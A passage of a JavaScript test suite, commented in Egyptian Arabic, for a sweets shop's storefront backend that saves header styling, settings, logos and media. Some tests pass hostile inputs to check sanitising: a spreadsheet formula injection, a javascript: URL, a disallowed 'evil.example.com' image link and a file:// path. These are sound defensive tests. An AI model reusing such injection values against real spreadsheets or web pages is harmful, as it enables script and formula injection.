    header_font: 'comic-sans',
    header_size: '900',
    header_line1_color: 'red',
    header_typing_speed: '5',
    header_wave: 'يمكن',
  });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.header.header_line1, 'اسم المتجر');
  assert.equal(result.header.header_font, 'cairo');
  assert.equal(result.header.header_size, '44');
  assert.equal(result.header.header_line1_color, '#ffd36a');
  assert.equal(result.header.header_typing_speed, '30');
  assert.equal(result.header.header_wave, 'on');
});

test('header.save مش بيلمس باقي إعدادات المتجر، والنص بيطلع آمن في الشيت', () => {
  const service = serviceWith({ settings: { delivery_fee: '20' } });
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('headerSave', { token, header_line1: '=HYPERLINK("http://x")' });
  assert.equal(result.ok, true, result.error);
  const sheet = service.book.getSheetByName('الإعدادات');
  const map = {};
  sheet.data.slice(1).forEach((row) => { if (row[0]) map[row[0]] = row[1]; });
  assert.equal(map.delivery_fee, '20', 'سعر التوصيل ما اتغيّرش');
  assert.ok(String(map.header_line1).startsWith("'"), 'النص اللي بيبدأ بـ= بيتسبق بعلامة');
});

test('header.save بيحفظ الحقول الجديدة (وزن، مؤثرات بسرعاتها، ملصقات، فقاعة، إطار، ظل، خلفية)', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('headerSave', {
    token,
    header_line1: 'روز سويتس',
    header_weight: 'black',
    header_italic: 'on',
    header_letter_spacing: '2',
    header_opacity: '90',
    header_direction: 'rtl',
    header_align: 'center',
    header_style: 'festive',
    header_rise: 'on',
    header_rise_speed: '700',
    header_shake: 'on',
    header_shake_speed: '1200',
    header_fade: 'off',
    header_wave_speed: '2500',
    header_sparkle_speed: '1800',
    header_stickers: 'star, rose, star, banana, confetti',
    header_bubble: 'pill',
    header_bubble_color: '#16224a',
    header_bubble_alpha: '70',
    header_frame_width: '3',
    header_frame_color: '#ff9db1',
    header_shadow_offset: '4',
    header_shadow_color: '#000000',
    header_bg_image: 'https://drive.google.com/thumbnail?id=abc&sz=w1200',
    header_bg_overlay: '40',
  });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.header.header_weight, 'black');
  assert.equal(result.header.header_italic, 'on');
  assert.equal(result.header.header_letter_spacing, '2');
  assert.equal(result.header.header_rise, 'on');
  assert.equal(result.header.header_rise_speed, '700');
  assert.equal(result.header.header_shake_speed, '1200');
  assert.equal(result.header.header_stickers, 'star,rose,confetti', 'مكرر ومش معروف بيتشالوا');
  assert.equal(result.header.header_bubble, 'pill');
  assert.equal(result.header.header_frame_width, '3');
  assert.equal(result.header.header_shadow_offset, '4');
  assert.equal(result.header.header_bg_image, 'https://drive.google.com/thumbnail?id=abc&sz=w1200');
  assert.equal(result.header.header_bg_overlay, '40');
});

test('header.save بيرفض القيم الغريبة ويرجعها للافتراضي (شكل، فقاعة، اتجاه، خلفية مش مسموحة)', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('headerSave', {
    token,
    header_line1: 'روز',
    header_weight: 'fat',
    header_direction: 'up',
    header_align: 'middle',
    header_bubble: 'circle',
    header_bg_image: 'https://evil.example.com/x.jpg',
    header_opacity: '500',
    header_frame_width: '99',
  });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.header.header_weight, 'black');
  assert.equal(result.header.header_direction, 'rtl');
  assert.equal(result.header.header_align, 'center');
  assert.equal(result.header.header_bubble, 'none');
  assert.equal(result.header.header_bg_image, '', 'نطاق مش مسموح بيتشال');
  assert.equal(result.header.header_opacity, '100');
  assert.equal(result.header.header_frame_width, '8');
});

test('رفع صورة خلفية الهيدر: للمالك بس، وبيرجع رابط صورة من درايف', () => {
  const service = serviceWith();
  const denied = service.run('headerImageSave', { image: pngDataUrl() });
  assert.equal(denied.ok, false, 'غير المالك ما يرفعش');
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('headerImageSave', { token, image: pngDataUrl() });
  assert.equal(result.ok, true, result.error);
  assert.match(result.image.url, /^https:\/\/drive\.google\.com\/thumbnail\?id=/);
  assert.ok(result.image.fileId);
});

test('رفع صورة خلفية الهيدر: بيرفض الملف اللي مش صورة', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('headerImageSave', { token, image: 'data:image/png;base64,bm90LWEtcG5n' });
  assert.equal(result.ok, false);
  assert.match(result.error, /مش صورة/);
});

test('header.save بيقبل صورة زيادة كـData URL ويرفعها درايف ويحفظ الرابط', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('headerSave', {
    token,
    header_line1: 'روز سويتس',
    header_extra_image: pngDataUrl(),
    header_extra_where: 'beside',
    header_extra_size: '34',
  });
  assert.equal(result.ok, true, result.error);
  assert.match(result.header.header_extra_image, /^https:\/\/drive\.google\.com\/thumbnail\?id=/, 'الرابط الطويل بيتحوّل لرابط درايف');
  assert.equal(result.header.header_extra_where, 'beside');
  assert.equal(result.header.header_extra_size, '34');
});

test('header.save بيقبل صورة خلفية Data URL، والفاضي بيمسحها', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const first = service.run('headerSave', { token, header_line1: 'روز', header_bg_image: pngDataUrl() });
  assert.equal(first.ok, true, first.error);
  assert.match(first.header.header_bg_image, /^https:\/\/drive\.google\.com/);
  // الفاضي = مسح صريح (قرار وائل: التطبيق بيبعت الصف كامل).
  const cleared = service.run('headerSave', { token, header_line1: 'روز', header_bg_image: '', header_extra_image: '' });
  assert.equal(cleared.header.header_bg_image, '');
  assert.equal(cleared.header.header_extra_image, '');
});

test('الجديد بيحذف القديم: صورة بتمسح الكانفس، وفيديو بيمسح الصورة والكانفس', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const canvas = JSON.stringify({ v: 1, bg: { kind: 'gradient', from: '#f7c6da', to: '#e07aa6', dir: 'v' }, layers: [{ id: 't1', kind: 'text', text: 'روز', x: 0.5, y: 0.4, w: 0.6, h: 0.2 }] });
  const withCanvas = service.run('headerSave', { token, header_line1: 'روز', header_canvas: canvas });
  assert.equal(withCanvas.header.header_canvas, '', 'الكانفس مبقاش بيتحفظ خالص');

  // رفع صورة والتطبيق لسه بيبعت الكانفس القديم معاه: الصورة تكسب والكانفس يتمسح.
  const withImage = service.run('headerSave', { token, header_line1: 'روز', header_canvas: canvas, header_bg_image: pngDataUrl() });
  assert.match(withImage.header.header_bg_image, /^https:\/\/drive\.google\.com/);
  assert.equal(withImage.header.header_canvas, '', 'الصورة مسحت الكانفس');

  // رفع فيديو بعد الصورة: الفيديو يمسح الصورة والكانفس.
  const withVideo = service.run('headerSave', {
    token, header_line1: 'روز', header_canvas: canvas,
    header_bg_image: withImage.header.header_bg_image,
    header_bg_media: 'https://drive.google.com/uc?export=download&id=abc123456789', header_bg_media_type: 'video',
  });
  assert.equal(withVideo.header.header_bg_media, 'https://drive.google.com/uc?export=download&id=abc123456789');
  assert.equal(withVideo.header.header_bg_image, '', 'الفيديو مسح الصورة');
  assert.equal(withVideo.header.header_canvas, '', 'الفيديو مسح الكانفس');

  // حفظ نص لوحده مش بيلمس الوسائط.
  const textOnly = service.run('headerSave', { token, header_line1: 'اسم جديد' });
  assert.equal(textOnly.header.header_bg_media, 'https://drive.google.com/uc?export=download&id=abc123456789', 'تعديل النص مش بيمسح الفيديو');
});

test('صورة زيادة بايظة بترفض الحفظ برسالة عربية عن الصورة', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('headerSave', { token, header_line1: 'روز', header_extra_image: 'data:image/png;base64,bm90LWEtcG5n' });
  assert.equal(result.ok, false);
  assert.equal(result.field, 'header_extra_image');
  assert.match(result.error, /مش صورة/);
});

test('header_extra_where بيرجع above لأي قيمة غريبة', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('headerSave', { token, header_line1: 'روز', header_extra_where: 'under' });
  assert.equal(result.header.header_extra_where, 'above');
});

test('header.save بيحفظ حقول الحركات والبارتيكل، والقيم الغريبة ترجع للافتراضي', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', {
    token,
    header_line1: 'روز سويتس',
    header_anim_in: 'bounce_up',
    header_anim_in_ms: '800',
    header_anim_in_delay: '200',
    header_anim_out: 'glitch',
    header_anim_loop: 'marquee',
    header_anim_loop2: 'pulse',
    header_anim_loop2_ms: '2200',
    header_marquee_dir: 'ltr',
    header_marquee_speed: '120',
    header_neon: 'on',
    header_neon_color: '#00e5ff',
    header_shadow_3d: 'on',
    header_shadow_3d_depth: '6',
    header_highlight: 'on',
    header_blend: '80',
    header_particles: 'snow,rain,snow,lava',
    header_particles_density: 'high',
    header_particles_speed: '4',
    header_particles_size: '20',
    header_particles_color: '#ffffff',
  });
  assert.equal(saved.ok, true, saved.error);
  assert.equal(saved.header.header_anim_in, 'bounce_up');
  assert.equal(saved.header.header_anim_in_ms, '800');
  assert.equal(saved.header.header_anim_out, 'glitch');
  assert.equal(saved.header.header_anim_loop2, 'pulse');
  assert.equal(saved.header.header_anim_loop2_ms, '2200');
  assert.equal(saved.header.header_marquee_dir, 'ltr');
  assert.equal(saved.header.header_marquee_speed, '120');
  assert.equal(saved.header.header_neon, 'on');
  assert.equal(saved.header.header_shadow_3d_depth, '6');
  assert.equal(saved.header.header_blend, '80');
  assert.equal(saved.header.header_particles, 'snow,rain', 'المكرر والمش معروف بيتشالوا');
  assert.equal(saved.header.header_particles_density, 'high');
  assert.equal(saved.header.header_particles_color, '#ffffff');

  const broken = service.run('headerSave', {
    token,
    header_line1: 'روز',
    header_anim_in: 'explode',
    header_anim_loop: 'teleport',
    header_particles: 'lava',
    header_particles_density: 'huge',
    header_particles_speed: '99',
    header_blend: '300',
    header_anim_in_ms: '5',
  });
  assert.equal(broken.header.header_anim_in, 'none');
  assert.equal(broken.header.header_anim_loop, 'none');
  assert.equal(broken.header.header_particles, '');
  assert.equal(broken.header.header_particles_density, 'medium');
  assert.equal(broken.header.header_particles_speed, '5');
  assert.equal(broken.header.header_blend, '100');
  assert.equal(broken.header.header_anim_in_ms, '150');
});

test('header.save بيحفظ لون خلفية الهيدر، والفاضي بيمسحه', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', { token, header_line1: 'روز', header_bg_color: '#7a1f3d' });
  assert.equal(saved.header.header_bg_color, '#7a1f3d');
  const broken = service.run('headerSave', { token, header_line1: 'روز', header_bg_color: 'red' });
  assert.equal(broken.header.header_bg_color, '', 'قيمة غلط بترجع لفاضي');
});

test('header.save بيحفظ السطور ٣/٤/٥ ومقاسها ومكان الكلام، وheader.get بيرجّعهم', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', {
    token,
    header_line1: 'حلويات روز ميت الديبه',
    header_line3: 'توصيل لكل المناطق',
    header_line4: 'من ١٠ ص لـ١٢ بالليل',
    header_line5: 'الدفع كاش',
    header_line3_color: '#FF0000',
    header_line3_colors: '#00ff00,#0000ff',
    header_size2: '20',
    header_size3: '9',
    header_size4: '',
    header_v_offset: '-40',
  });
  assert.equal(saved.ok, true, saved.error);
  const read = service.run('headerGet', {}).header;
  assert.equal(read.header_line3, 'توصيل لكل المناطق');
  assert.equal(read.header_line4, 'من ١٠ ص لـ١٢ بالليل');
  assert.equal(read.header_line5, 'الدفع كاش');
  assert.equal(read.header_line3_color, '#ff0000');
  assert.equal(read.header_line3_colors, '#00ff00,#0000ff');
  assert.equal(read.header_size2, '20');
  assert.equal(read.header_size3, '18', 'أقل من ١٨ بيرجع لـ١٨');
  assert.equal(read.header_size4, '', 'فاضي = نسبة من السطر الأول');
  assert.equal(read.header_v_offset, '-40');
});

test('header.save بيرفض القيم الغلط للسطور الجديدة بدل ما يكسر الشكل', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', {
    token,
    header_line3: 'ا'.repeat(60),
    header_line3_color: 'red',
    header_line3_colors: 'blue,#00ff00',
    header_size2: 'كبير',
    header_v_offset: '500',
  });
  assert.equal(saved.header.header_line3.length, 40);
  assert.equal(saved.header.header_line3_color, '#fff3c4');
  assert.equal(saved.header.header_line3_colors, '#00ff00');
  assert.equal(saved.header.header_size2, '');
  assert.equal(saved.header.header_v_offset, '80');
});

test('header.save بيحفظ الملصقات المخصصة ومقاسها، وبيرفع الـData URL درايف', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const png = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8AAAwAB/wD/1uHmAAAAAElFTkSuQmCC';
  const saved = service.run('headerSave', {
    token,
    header_line1: 'روز',
    header_sticker_custom: png,
    header_sticker_custom2: 'https://drive.google.com/thumbnail?id=abc&sz=w400',
    header_sticker_custom_size: '200',
    header_sticker_custom_size2: '20',
  });
  assert.equal(saved.ok, true, saved.error);
  const read = service.run('headerGet', {}).header;
  assert.match(read.header_sticker_custom, /^https:\/\/drive\.google\.com\/thumbnail\?id=/,
    'الملصق المرفوع اتحول لرابط درايف');
  assert.equal(read.header_sticker_custom2, 'https://drive.google.com/thumbnail?id=abc&sz=w400');
  assert.equal(read.header_sticker_custom_size, '64', 'أقصى مقاس ٦٤');
  assert.equal(read.header_sticker_custom_size2, '20');
});

test('header.save بيحفظ وسائط الخلفية والصورة الزيادة وأنواعها', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', {
    token,
    header_line1: 'روز',
    header_bg_media: 'https://drive.google.com/file/d/vid/preview',
    header_bg_media_type: 'video',
    header_extra_media: 'https://cdn.example.test/anim.gif',
    header_extra_media_type: 'gif',
  });
  assert.equal(saved.ok, true, saved.error);
  const read = service.run('headerGet', {}).header;
  assert.equal(read.header_bg_media, 'https://drive.google.com/file/d/vid/preview');
  assert.equal(read.header_bg_media_type, 'video');
  assert.equal(read.header_extra_media, 'https://cdn.example.test/anim.gif');
  assert.equal(read.header_extra_media_type, 'gif');

  // رابط غلط = بيتشال (القيمة غير الصالحة بتترجم لفاضي)، والنوع الغريب بيرجع image.
  const bad = service.run('headerSave', { token, header_line1: 'روز', header_bg_media: 'javascript:alert(1)', header_bg_media_type: 'flash' });
  assert.equal(bad.header.header_bg_media, '', 'الرابط الغلط بيتشال');
  assert.equal(bad.header.header_bg_media_type, 'image');
});

test('header.save بيحفظ اتجاه كل سطر، والافتراضي auto', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', { token, header_line1: 'Rose sweets', header_line1_dir: 'ltr', header_line2_dir: 'عكسي' });
  assert.equal(saved.header.header_line1_dir, 'ltr');
  assert.equal(saved.header.header_line2_dir, 'auto', 'قيمة غريبة = auto');
  assert.equal(saved.header.header_line5_dir, '', 'الحقل الغايب ما بيتكتبش');
});

test('header.image.save و header.video.save متوصّلين، والفيديو محتاج مالك', () => {
  const service = serviceWith();
  const open = JSON.parse(service.context.handle(null, { action: 'header.video.save', video: 'x' }).getContent());
  assert.equal(open.ok, false);
  assert.equal(open.error.length > 0, true);
});

test('رفع فيديو الهيدر: بيرفض اللي مش فيديو، ويقبل mp4 حقيقي ويرجّع رابط https', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const fake = Buffer.from('not a video at all, just text bytes').toString('base64');
  const bad = service.run('headerVideoSave', { token, video: `data:video/mp4;base64,${fake}` });
  assert.equal(bad.ok, false);
  assert.match(bad.error, /فيديو/);
  const wrongType = service.run('headerVideoSave', { token, video: `data:video/avi;base64,${fake}` });
  assert.equal(wrongType.ok, false);

  // ملف MP4 مصغّر: أول ٨ بايتات فيها ftyp وبعده بيانات
  const head = Buffer.from([0x00, 0x00, 0x00, 0x18, 0x66, 0x74, 0x79, 0x70, 0x6D, 0x70, 0x34, 0x32, 0x00, 0x00, 0x00, 0x00]);
  const mp4 = Buffer.concat([head, Buffer.alloc(64, 1)]).toString('base64');
  const good = service.run('headerVideoSave', { token, video: `data:video/mp4;base64,${mp4}` });
  assert.equal(good.ok, true, good.error);
  assert.match(good.video.url, /^https:\/\/drive\.google\.com\/uc\?export=download&id=/);
});

test('موضع الصورة الزيادة بيتحفظ في الشيت', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', { token, header_line1: 'روز', header_extra_x: '15', header_extra_y: '120' });
  assert.equal(saved.header.header_extra_x, '15');
  assert.equal(saved.header.header_extra_y, '120', 'أقصى حد ١٢٠');
});

test('header.save بيحفظ header_text_x وتسلسل الحركات ومقاس الصورة الزيادة الكبير', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', {
    token,
    header_line1: 'روز',
    header_text_x: '-90',
    header_extra_size: '150',
    header_anim_sequence: 'fade:600:0,zoom_loop:2400:0,teleport:900:0',
  });
  assert.equal(saved.header.header_text_x, '-90');
  assert.equal(saved.header.header_extra_size, '150');
  assert.equal(saved.header.header_anim_sequence, 'fade:600:0,zoom_loop:2400:0', 'الخطوة المجهولة بتتشال');
  const clamped = service.run('headerSave', { token, header_line1: 'روز', header_text_x: '999', header_extra_size: '999' });
  assert.equal(clamped.header.header_text_x, '120');
  assert.equal(clamped.header.header_extra_size, '160');
});

/* ===== حفظ إعدادات المتجر من تطبيق المالك ===== */

test('settings.save كان مش موجود في الخدمة (سبب فشل حفظ اللوجو) وبقى موجود للمالك بس', () => {
  const service = serviceWith();
  // اللي كان بيحصل: الأكشن مش موجود، فالتطبيق بياخد رد «الخدمة مافيهاش الطلب ده».
  const unknown = JSON.parse(service.context.handle(null, { action: 'settings.setImage', image: 'x' }).getContent());
  assert.equal(unknown.ok, false);
  assert.match(unknown.error, /مش قابل|مالك|مفيش|مفيش فيديو|صورة/);
  const denied = service.run('settingsSave', { 'اسم المتجر': 'اسم من حد غريب' });
  assert.equal(denied.ok, false);
  assert.equal(denied.error.length > 0, true);
});

test('settings.save بتوكن المالك بيكتب في تبويب الإعدادات وبيرجع القيم', () => {
  const service = serviceWith({ settings: { delivery_fee: '20', 'اسم المتجر': 'حلويات روز' } });
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('settingsSave', {
    token,
    'اسم المتجر': 'حلويات روز ميت الديبه',
    'وصف المتجر': 'حلويات شرقية',
    'رقم واتساب الطلبات': '01013983753',
    delivery_fee: '25',
  });
  assert.equal(saved.ok, true, saved.error);
  assert.equal(saved.settings['اسم المتجر'], 'حلويات روز ميت الديبه');
  assert.equal(saved.settings['وصف المتجر'], 'حلويات شرقية');
  assert.equal(saved.settings.delivery_fee, '25');
});

test('settings.save مش بيلمس مفاتيح الهيدر ولا بيكتب مفاتيح غريبة', () => {
  const service = serviceWith({ settings: { header_line1: 'ROSE SWEETS' } });
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('settingsSave', { token, header_line1: 'مش المفروض', 'اسم المتجر': 'روز' });
  assert.equal(saved.ok, true);
  assert.equal(saved.settings.header_line1, 'ROSE SWEETS', 'مفتاح الهيدر ما اتلمسش');
  assert.equal(Object.prototype.hasOwnProperty.call(saved.settings, 'مش المفروض'), false);
});

test('settings.image.save بيرفع اللوجو ويرجّع رابط درايف، والفاضي بيترفض', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const empty = service.run('settingsImageSave', { token, image: '' });
  assert.equal(empty.ok, false);
  const png = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8AAAwAB/wD/1uHmAAAAAElFTkSuQmCC';
  const saved = service.run('settingsImageSave', { token, image: png, key: 'لوجو المتجر' });
  assert.equal(saved.ok, true, saved.error);
  assert.match(saved.image.url, /^https:\/\/drive\.google\.com\/thumbnail\?id=/);
  assert.equal(saved.settings['لوجو المتجر'], saved.image.url, 'اللوجو اتحفظ في نفس الخطوة');
});

test('settings.save بيقبل أسماء camelCase اللي تطبيق المالك بيبعتها', () => {
  const service = serviceWith({ settings: { delivery_fee: '20' } });
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('settingsSave', {
    token,
    storeName: 'حلويات روز ميت الديبه',
    storeDesc: 'حلويات شرقية',
    logoUrl: 'https://drive.google.com/thumbnail?id=abc&sz=w900',
    whatsapp: '01013983753',
    shopPhone: '01013983753',
    delivery: '25',
  });
  assert.equal(saved.ok, true, saved.error);
  assert.equal(saved.settings['اسم المتجر'], 'حلويات روز ميت الديبه');
  assert.equal(saved.settings['وصف المتجر'], 'حلويات شرقية');
  assert.equal(saved.settings['لوجو المتجر'], 'https://drive.google.com/thumbnail?id=abc&sz=w900');
  assert.equal(saved.settings['رقم واتساب الطلبات'], '01013983753');
  assert.equal(saved.settings.shop_phone, '01013983753');
  assert.equal(saved.settings.delivery_fee, '25');
});

test('header.save بيحفظ ملاءمة صورة الخلفية', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', { token, header_line1: 'روز', header_bg_fit: 'cover' });
  assert.equal(saved.header.header_bg_fit, 'cover');
  const fallback = service.run('headerSave', { token, header_line1: 'روز', header_bg_fit: 'stretch' });
  assert.equal(fallback.header.header_bg_fit, 'contain');
});

test('header.save بيحفظ إزاحة وتكبير كل سطر لوحده', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', {
    token,
    header_line1: 'روز',
    header_line1_x: '-40',
    header_line2_scale: '150',
    header_line3_y: '300',
    header_line4_scale: '10',
  });
  assert.equal(saved.header.header_line1_x, '-40');
  assert.equal(saved.header.header_line2_scale, '150');
  assert.equal(saved.header.header_line3_y, '120', 'أقصى إزاحة ١٢٠');
  assert.equal(saved.header.header_line4_scale, '50', 'أقل تكبير ٥٠٪');
  assert.equal(saved.header.header_line5_x, '', 'غير المحدد بيفضل فاضي');
});

/* ===== الحماية من مسح الهيدر بحفظ جزئي (اللي حصل فعلاً على المتجر الحي) ===== */

test('header.save بحقول ناقصة ما بيمسحش النص الموجود', () => {
  const service = serviceWith({
    settings: { header_line1: 'ROSE SWEETS', header_line2: 'Happy New Year', header_font: 'amiri' },
  });
  const token = tokenFor(service, OWNER, 'owner1234');
  // حفظ جزئي: الحقول الناقصة ما تتلمسش
  const saved = service.run('headerSave', { token, header_font: 'cairo' });
  assert.equal(saved.ok, true, saved.error);
  assert.equal(saved.header.header_line1, 'ROSE SWEETS', 'النص فضل زي ما هو');
  assert.equal(saved.header.header_line2, 'Happy New Year');
  assert.equal(saved.header.header_font, 'cairo', 'اللي اتبعت اتغير');
});

test('القيمة الفاضية بتمسح، وheader_clear لسه شغال كطريقة تانية', () => {
  const service = serviceWith({ settings: { header_line1: 'ROSE SWEETS', header_line2: 'Happy New Year' } });
  const token = tokenFor(service, OWNER, 'owner1234');
  const quiet = service.run('headerSave', { token, header_line1: '' });
  assert.equal(quiet.header.header_line1, '', 'الفاضي بيمسح السطر');
  assert.equal(quiet.header.header_line2, 'Happy New Year', 'اللي ما اتبعتش ما اتلمسش');
  const cleared = service.run('headerSave', { token, header_clear: 'header_line2' });
  assert.equal(cleared.header.header_line2, '', 'header_clear لوحده بيمسح');
  const all = service.run('headerSave', { token, header_clear: 'all' });
  assert.equal(all.header.header_line1, '');
  assert.equal(all.header.header_line2, '');
});

test('اللوجو: Data URL بيترفع درايف، والقيمة غير الصالحة ما بتمسحش اللوجو القديم', () => {
  const service = serviceWith({ settings: { 'لوجو المتجر': 'https://drive.google.com/thumbnail?id=old&sz=w900' } });
  const token = tokenFor(service, OWNER, 'owner1234');
  const bad = service.run('settingsSave', { token, 'لوجو المتجر': 'file:///tmp/photo.jpg' });
  assert.equal(bad.ok, false);
  assert.match(bad.error, /اللوجو/);
  assert.equal(service.run('settingsGetProbe' in {} ? 'x' : 'settingsSave', { token, 'وصف المتجر': 'Rose sweets' }).settings['لوجو المتجر'],
    'https://drive.google.com/thumbnail?id=old&sz=w900', 'اللوجو القديم فضل زي ما هو');
  const png = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8AAAwAB/wD/1uHmAAAAAElFTkSuQmCC';
  const good = service.run('settingsSave', { token, 'لوجو المتجر': png });
  assert.equal(good.ok, true, good.error);
  assert.match(good.settings['لوجو المتجر'], /^https:\/\/drive\.google\.com\/thumbnail\?id=/);
});

/* ===== الصفر رقم مش نص فاضي + أسماء بديلة للوجو والتوكن ===== */

test('القيمة الرقمية صفر بترجع "0" من الإعدادات (سبب اختلاف ١٣ حقل)', () => {
  const service = serviceWith({
    settings: {
      header_letter_spacing: 0,
      header_frame_width: 0,
      header_shadow_offset: 0,
      header_anim_out_delay: 0,
      header_size: 24,
    },
  });
  const read = service.run('headerGet', {}).header;
  assert.equal(read.header_letter_spacing, '0', 'الصفر بيرجع 0 مش فاضي');
  assert.equal(read.header_frame_width, '0');
  assert.equal(read.header_shadow_offset, '0');
  assert.equal(read.header_anim_out_delay, '0');
  assert.equal(read.header_size, '24', 'الأرقام التانية زي ما هي');
});

test('حفظ كامل لكل حقول الهيدر وقراءتها بترجع نفس القيم (صفر فرق)', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  // كل المفاتيح بقيم حقيقية: أرقام، ألوان، on/off، نصوص
  const full = {
    header_line1: 'ROSE SWEETS', header_line2: 'Happy New Year', header_line3: 'سطر تالت',
    header_line4: '', header_line5: '', header_font: 'amiri', header_size: '26',
    header_size2: '20', header_size3: '', header_size4: '', header_size5: '',
    header_v_offset: '-10', header_text_x: '-30', header_bg_fit: 'cover',
    header_line1_color: '#ffd36a', header_line2_color: '#fff3c4', header_line3_color: '#9ec5ff',
    header_line4_color: '#ffffff', header_line5_color: '#ffffff',
    header_line1_colors: '#2ec4b6,#b0285a', header_line2_colors: '', header_line3_colors: '',
    header_line4_colors: '', header_line5_colors: '',
    header_line1_dir: 'ltr', header_line2_dir: 'auto', header_line3_dir: 'auto',
    header_line4_dir: 'auto', header_line5_dir: 'auto',
    header_line1_x: '-20', header_line1_y: '10', header_line1_scale: '130',
    header_line2_x: '', header_line2_y: '', header_line2_scale: '',
    header_line3_x: '', header_line3_y: '', header_line3_scale: '',
    header_line4_x: '', header_line4_y: '', header_line4_scale: '',
    header_line5_x: '', header_line5_y: '', header_line5_scale: '',
    header_weight: 'black', header_italic: 'off', header_letter_spacing: '0',
    header_opacity: '100', header_direction: 'rtl', header_align: 'center', header_style: 'classic',
    header_typing: 'on', header_typing_speed: '90', header_wave: 'on', header_wave_speed: '3000',
    header_sparkle: 'on', header_sparkle_speed: '2600', header_rise: 'off', header_rise_speed: '900',
    header_shake: 'off', header_shake_speed: '1400', header_fade: 'off', header_fade_speed: '3600',
    header_ornament: 'on', header_stickers: 'star,flourish,heart', header_bubble: 'none',
    header_bubble_color: '#12204a', header_bubble_alpha: '55', header_frame_width: '0',
    header_frame_color: '#ffd36a', header_shadow_offset: '0', header_shadow_color: '#000000',
    header_bg_image: '', header_bg_overlay: '35', header_bg_color: '',
    header_extra_image: '', header_extra_where: 'above', header_extra_size: '28',
    header_extra_x: '', header_extra_y: '', header_bg_media: '', header_bg_media_type: 'image',
    header_extra_media: '', header_extra_media_type: 'image',
    header_anim_in: 'none', header_anim_in_ms: '600', header_anim_in_delay: '0',
    header_anim_out: 'none', header_anim_out_ms: '600', header_anim_out_delay: '0',
    header_anim_loop: 'none', header_anim_loop_ms: '3000', header_anim_loop_delay: '0',
    header_anim_loop2: 'none', header_anim_loop2_ms: '3000', header_anim_sequence: 'fade:600:0,zoom_loop:2400:0',
    header_marquee_dir: 'rtl', header_marquee_speed: '60',
    header_neon: 'off', header_neon_color: '#ff4fd8', header_shadow_3d: 'off', header_shadow_3d_depth: '4',
    header_highlight: 'off', header_highlight_color: '#ffe066', header_blend: '100',
    header_particles: '', header_particles_density: 'medium', header_particles_speed: '3',
    header_particles_size: '14', header_particles_color: '',
    header_sticker_custom: '', header_sticker_custom2: '', header_sticker_custom3: '',
    header_sticker_custom_size: '36', header_sticker_custom_size2: '', header_sticker_custom_size3: '',
  };
  const saved = service.run('headerSave', { token, ...full });
  assert.equal(saved.ok, true, saved.error);
  const read = service.run('headerGet', {}).header;
  const diffs = Object.keys(full).filter((key) => String(full[key]) !== String(read[key] === undefined ? '' : read[key]));
  assert.deepEqual(diffs, [], `حقول مختلفة: ${diffs.join(', ')}`);
});

test('settings.image.save بيقبل key=logo كاسم بديل للوجو', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const png = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8AAAwAB/wD/1uHmAAAAAElFTkSuQmCC';
  const saved = service.run('settingsImageSave', { token, image: png, key: 'logo' });
  assert.equal(saved.ok, true, saved.error);
  assert.equal(saved.settings['لوجو المتجر'], saved.image.url, 'اللوجو اتحفظ في مفتاحه الصح');
});

test('بوابة المالك بتقبل أسماء التوكن البديلة (ownerToken/auth)', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  for (const field of ['ownerToken', 'auth', 'access_token']) {
    const saved = service.run('settingsSave', { [field]: token, 'وصف المتجر': `وصف ${field}` });
    assert.equal(saved.ok, true, `${field}: ${saved.error}`);
  }
});

/* ===== الباتش: مفتاح اللوجو بيتفحص قبل الرفع، والكتابة بعد توثيق واحد ===== */

